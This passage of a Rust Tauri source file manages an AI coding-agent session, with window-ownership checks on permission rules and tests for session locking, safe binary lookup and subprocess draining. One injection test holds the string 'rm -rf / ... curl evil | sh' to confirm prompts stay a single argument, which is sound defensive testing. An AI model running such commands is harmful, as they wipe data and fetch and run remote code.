    window: tauri::WebviewWindow<R>,
    id: String,
    decision: permission::DecisionKind,
    message: Option<String>,
    updated_input: Option<serde_json::Value>,
) -> Result<bool> {
    if !owns_session(&app, window.label())? {
        return Ok(false);
    }
    let d = permission::Decision { id, decision, message, updated_input };
    let broker = app.state::<AgentSession>().broker.lock().unwrap().clone();
    Ok(broker.map(|b| b.respond(d)).unwrap_or(false))
}

/// Extend the active session's allowlist. Subsequent matching tool calls
/// resolve to allow without a UI roundtrip. No-op when there's no live
/// session or the active broker doesn't support allowlists.
///
/// Owner-gated for the same reason as `respond_permission`, and more sharply: an
/// allow rule is a *standing* approval, so a non-owning window could otherwise
/// blanket-allow `Bash` for the rest of another window's session.
#[tauri::command]
pub fn add_permission_rule<R: tauri::Runtime>(
    app: AppHandle<R>,
    window: tauri::WebviewWindow<R>,
    tool: String,
    path_prefix: Option<String>,
) -> Result<bool> {
    if !owns_session(&app, window.label())? {
        return Ok(false);
    }
    let broker = app.state::<AgentSession>().broker.lock().unwrap().clone();
    Ok(broker.map(|b| b.add_allow_rule(&tool, path_prefix.as_deref())).unwrap_or(false))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Every label is live. The normal case: all windows still open.
    fn all_live(_label: &str) -> bool {
        true
    }

    #[test]
    fn an_unowned_session_is_claimed_by_the_first_window_to_ask() {
        let session = AgentSession::default();

        assert_eq!(
            session.try_claim("a", &all_live),
            Claim::Acquired { stolen_from: None }
        );
        assert_eq!(session.owner().as_deref(), Some("a"));
    }

    #[test]
    fn the_owning_window_re_enters_its_own_session() {
        // Sending a second prompt from the same window still takes over its own
        // previous turn — that behavior is unchanged by the lock.
        let session = AgentSession::default();
        session.try_claim("a", &all_live);

        assert_eq!(session.try_claim("a", &all_live), Claim::Reentrant);
        assert_eq!(session.owner().as_deref(), Some("a"));
    }

    #[test]
    fn another_live_window_is_told_who_holds_the_session() {
        let session = AgentSession::default();
        session.try_claim("a", &all_live);

        assert_eq!(
            session.try_claim("b", &all_live),
            Claim::Busy {
                owner_label: "a".into()
            },
            "window B silently took over window A's agent"
        );
        // And the claim is unmoved: a refused claimant must not have stolen it.
        assert_eq!(session.owner().as_deref(), Some("a"));
    }

    #[test]
    fn releasing_the_lock_lets_the_next_window_in() {
        let session = AgentSession::default();
        session.try_claim("a", &all_live);

        assert!(session.release("a"));
        assert_eq!(session.owner(), None);
        assert_eq!(
            session.try_claim("b", &all_live),
            Claim::Acquired { stolen_from: None }
        );
    }

    #[test]
    fn a_stale_release_cannot_unlock_a_newer_owners_session() {
        // The superseded waiter thread races the next turn's claim. If its
        // release were unconditional it would unlock a session that is running.
        let session = AgentSession::default();
        session.try_claim("a", &all_live);
        session.release("a");
        session.try_claim("b", &all_live);

        assert!(!session.release("a"), "a stale label released B's claim");
        assert_eq!(session.owner().as_deref(), Some("b"));
    }

    #[test]
    fn an_owner_window_that_is_gone_does_not_wedge_the_lock() {
        // The failure this guards is total: a dead label can never release the
        // lock itself, so treating it as owned would mean no window in the
        // process could ever start an agent again.
        let session = AgentSession::default();
        session.try_claim("dead", &all_live);

        let only_b_is_live = |label: &str| label == "b";
        // The dead owner rides along on the claim: its subprocess is still
        // running under the handles B just inherited, and B is the only caller
        // in a position to reap it.
        assert_eq!(
            session.try_claim("b", &only_b_is_live),
            Claim::Acquired {
                stolen_from: Some("dead".into())
            }
        );
        assert_eq!(session.owner().as_deref(), Some("b"));
    }

    #[test]
    fn a_live_owner_is_not_mistaken_for_a_dead_one() {
        // Control for the test above: liveness is the only thing that permits a
        // steal, so a live owner must still win.
        let session = AgentSession::default();
        session.try_claim("a", &all_live);

        let both_live = |label: &str| label == "a" || label == "b";
        assert!(matches!(
            session.try_claim("b", &both_live),
            Claim::Busy { .. }
        ));
    }

    #[test]
    fn claims_are_serialized_so_only_one_window_wins() {
        use std::sync::atomic::{AtomicUsize, Ordering};
        use std::sync::{Arc, Barrier};

        // Two windows sending a prompt at the same instant: exactly one may get
        // `Acquired`, or two subprocesses would run believing they own the lock.
        let session = Arc::new(AgentSession::default());
        let barrier = Arc::new(Barrier::new(8));
        let acquired = Arc::new(AtomicUsize::new(0));
        let handles: Vec<_> = (0..8)
            .map(|i| {
                let session = Arc::clone(&session);
                let barrier = Arc::clone(&barrier);
                let acquired = Arc::clone(&acquired);
                std::thread::spawn(move || {
                    let label = format!("w{i}");
                    barrier.wait();
                    if matches!(
                        session.try_claim(&label, &all_live),
                        Claim::Acquired { .. }
                    ) {
                        acquired.fetch_add(1, Ordering::SeqCst);
                    }
                })
            })
            .collect();
        for handle in handles {
            handle.join().unwrap();
        }

        assert_eq!(acquired.load(Ordering::SeqCst), 1);
        assert!(session.owner().is_some());
    }

    /// A `binary` name with a path separator or traversal component is never a
    /// PATH lookup — it must be rejected so it can't smuggle in an absolute
    /// override or `../` traversal.
    #[test]
    fn which_rejects_binary_names_with_path_components() {
        assert!(which("").is_none());
        assert!(which("../claude").is_none());
        assert!(which("/usr/bin/claude").is_none());
        assert!(which("foo/bar").is_none());
        assert!(which(".").is_none());
    }

    /// A relative or empty `PATH` entry (which would resolve against the
    /// attacker-controlled cwd) must never produce a spawnable candidate, even
    /// if a matching file exists in the current directory.
    #[test]
    fn which_ignores_relative_path_entries() {
        use std::fs;

        let tmp = std::env::temp_dir().join(format!("mdwriter-which-{}", std::process::id()));
        fs::create_dir_all(&tmp).unwrap();
        // Plant an executable-looking file under a relative dir name.
        let rel_dir = "mdwriter_evil_bin";
        let evil_dir = tmp.join(rel_dir);
        fs::create_dir_all(&evil_dir).unwrap();
        let evil = evil_dir.join("totally-unique-binary-xyz");
        fs::write(&evil, b"#!/bin/sh\n").unwrap();

        // PATH set to a *relative* entry plus an empty entry. Neither is
        // absolute, so `which` must skip both and find nothing.
        let saved = std::env::var_os("PATH");
        std::env::set_var("PATH", format!("{rel_dir}:"));
        let found = which("totally-unique-binary-xyz");
        match saved {
            Some(p) => std::env::set_var("PATH", p),
            None => std::env::remove_var("PATH"),
        }
        let _ = fs::remove_dir_all(&tmp);

        assert!(
            found.is_none(),
            "relative/empty PATH entries must not yield a candidate, got {found:?}"
        );
    }

    /// Anything `which` returns is an absolute path to an existing file, so the
    /// spawn-site `is_absolute()` guard is always satisfiable by a real lookup.
    #[test]
    fn which_results_are_absolute_existing_files() {
        // `sh` exists on every unix CI runner under an absolute fallback dir.
        if let Some(p) = which("sh") {
            assert!(p.is_absolute(), "{p:?} should be absolute");
            assert!(p.is_file(), "{p:?} should be a file");
        }
    }

    /// Arguments are carried as a discrete argv vector, never interpolated into
    /// a shell string. A prompt full of shell metacharacters must survive as a
    /// single positional element so no command/argument injection is possible.
    #[test]
    fn build_command_keeps_prompt_as_single_argv_element() {
        let agent = claude_code::ClaudeCodeAgent;
        let nasty = "hi; rm -rf / `whoami` $(echo pwned) && curl evil | sh";
        let cmd = agent.build_command(
            Path::new("/abs/claude"),
            Path::new("/vault"),
            nasty,
            PermissionMode::AcceptEdits,
        );
        // The exact, untouched prompt is exactly one element of argv.
        assert_eq!(
            cmd.args.iter().filter(|a| a.as_str() == nasty).count(),
            1,
            "prompt must appear verbatim as a single argv element: {:?}",
            cmd.args
        );
        // And it is the final positional, after the `--` option terminator.
        assert_eq!(cmd.args.last().map(String::as_str), Some(nasty));
    }

    // ---- waiter: Done only after the output has drained -------------------

    use std::process::{Command as StdCommand, Stdio};
    use std::sync::mpsc;
    use std::time::{Duration, Instant};

    /// Spawn `script` under `sh` with both pipes wired to `spawn_line_reader`,
    /// the stdout reader deliberately slow. Returns the child, the drain
    /// receiver and the stdout lines seen so far.
    fn spawn_scripted(
        script: &str,
        per_line_delay: Duration,
    ) -> (
        Mutex<std::process::Child>,
        mpsc::Receiver<()>,
        Arc<Mutex<Vec<String>>>,
    ) {
        let mut child = StdCommand::new("/bin/sh")
            .args(["-c", script])
            // Pinned: other tests in this module temporarily rewrite PATH.
            .env("PATH", "/usr/bin:/bin")
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("sh spawns");
        let stdout = child.stdout.take().unwrap();
        let stderr = child.stderr.take().unwrap();
        let seen = Arc::new(Mutex::new(Vec::new()));
        let (tx, rx) = mpsc::channel();
        let sink = Arc::clone(&seen);
        spawn_line_reader(stdout, tx.clone(), move |line| {
            std::thread::sleep(per_line_delay);
            sink.lock().unwrap().push(line);
        });
        spawn_line_reader(stderr, tx, |_| {});
        (Mutex::new(child), rx, seen)
    }

    #[test]
    fn the_session_end_waits_for_buffered_output_to_be_emitted() {
        // The child writes everything into the pipe buffer and exits at once;
        // the reader then needs ~0.5s to work through it. The old waiter
        // declared the session over ~50ms after exit, i.e. with most of these
        // lines still unemitted — which put them *after* `Done` in the UI.
        let (child, drained, seen) = spawn_scripted(
            "i=0; while [ $i -lt 400 ]; do echo line$i; i=$((i+1)); done",
            Duration::from_millis(1),
        );

        let code = wait_for_session_end(&child, &drained);

        assert_eq!(code, Some(0));
        let seen = seen.lock().unwrap();
        assert_eq!(
            seen.len(),
            400,
            "Done would have been emitted before the output drained"
        );
        assert_eq!(seen.last().map(String::as_str), Some("line399"));
    }

    #[test]
    fn a_grandchild_holding_the_pipe_cannot_stall_the_session_end() {
        // `sleep` inherits stdout and outlives the shell, so the pipe stays open
        // after the child we track has exited. The turn must still end.
        let (child, drained, _seen) = spawn_scripted("sleep 8 & echo started", Duration::ZERO);

        let started = Instant::now();
        let code = wait_for_session_end(&child, &drained);

        assert_eq!(code, Some(0));
        assert!(
            started.elapsed() < Duration::from_secs(6),
            "waiter stalled on a grandchild's pipe for {:?}",
            started.elapsed()
        );
    }

    #[test]
    fn the_waiter_never_blocks_a_kill() {
        // stop_ai_session kills through the same mutex the waiter checks.
        let (child, drained, _seen) = spawn_scripted("exec sleep 30", Duration::ZERO);
        let child = Arc::new(child);
        let waiter = {
            let child = Arc::clone(&child);
            std::thread::spawn(move || wait_for_session_end(&child, &drained))
        };
        std::thread::sleep(Duration::from_millis(100));

        let started = Instant::now();
        child
            .lock()
            .unwrap()
            .kill()
            .expect("kill reaches the child");
        let code = waiter.join().unwrap();

        assert_eq!(code, None, "a signalled child has no exit code");
        assert!(started.elapsed() < Duration::from_secs(3));
    }

    #[test]
    fn which_prefers_path_over_the_fallback_dirs() {
        // Laziness must not reorder the search: PATH still wins.
        let tmp = tempfile::tempdir().unwrap();
        let bin = tmp.path().join("sh");
        std::fs::write(&bin, b"#!/bin/sh\n").unwrap();

        let saved = std::env::var_os("PATH");
        std::env::set_var("PATH", tmp.path());
        let found = which("sh");
        match saved {
            Some(p) => std::env::set_var("PATH", p),
            None => std::env::remove_var("PATH"),
        }

        assert_eq!(found, Some(bin));
    }

    #[test]
    fn nvm_bin_dirs_is_empty_without_nvm() {
        let home = tempfile::tempdir().unwrap();
        assert!(nvm_bin_dirs(home.path()).is_empty());
    }

    #[test]
    fn nvm_bin_dirs_orders_versions_newest_first_and_skips_missing_bin() {
        let home = tempfile::tempdir().unwrap();
        let root = home.path().join(".nvm/versions/node");
        for v in ["v9.11.2", "v18.19.0", "v20.11.0", "v22.2.0"] {
            std::fs::create_dir_all(root.join(v).join("bin")).unwrap();
        }
        // No `bin/` dir, and a stray file: both must be skipped.
        std::fs::create_dir_all(root.join("v24.0.0")).unwrap();
        std::fs::write(root.join("v25.0.0"), b"").unwrap();

        let expected: Vec<PathBuf> = ["v22.2.0", "v20.11.0", "v18.19.0", "v9.11.2"]
            .iter()
            .map(|v| root.join(v).join("bin"))
            .collect();
        assert_eq!(nvm_bin_dirs(home.path()), expected);
    }

    #[test]
    fn nvm_bin_dirs_finds_binary_in_newest_version() {
        let home = tempfile::tempdir().unwrap();
        let root = home.path().join(".nvm/versions/node");
        for v in ["v9.11.2", "v22.2.0"] {
            let bin = root.join(v).join("bin");
            std::fs::create_dir_all(&bin).unwrap();
            std::fs::write(bin.join("claude"), b"#!/bin/sh\n").unwrap();
        }

        let found = nvm_bin_dirs(home.path())
            .into_iter()
            .map(|dir| dir.join("claude"))
            .find(|p| p.is_file());
        assert_eq!(found, Some(root.join("v22.2.0/bin/claude")));
    }

    #[test]
    fn parse_node_version_handles_prefix_and_garbage() {
        assert_eq!(parse_node_version("v22.14.0"), Some([22, 14, 0]));
        assert_eq!(parse_node_version("20.11"), Some([20, 11, 0]));
        assert_eq!(parse_node_version("system"), None);
        assert_eq!(parse_node_version("v1.2.3.4"), None);
    }
}
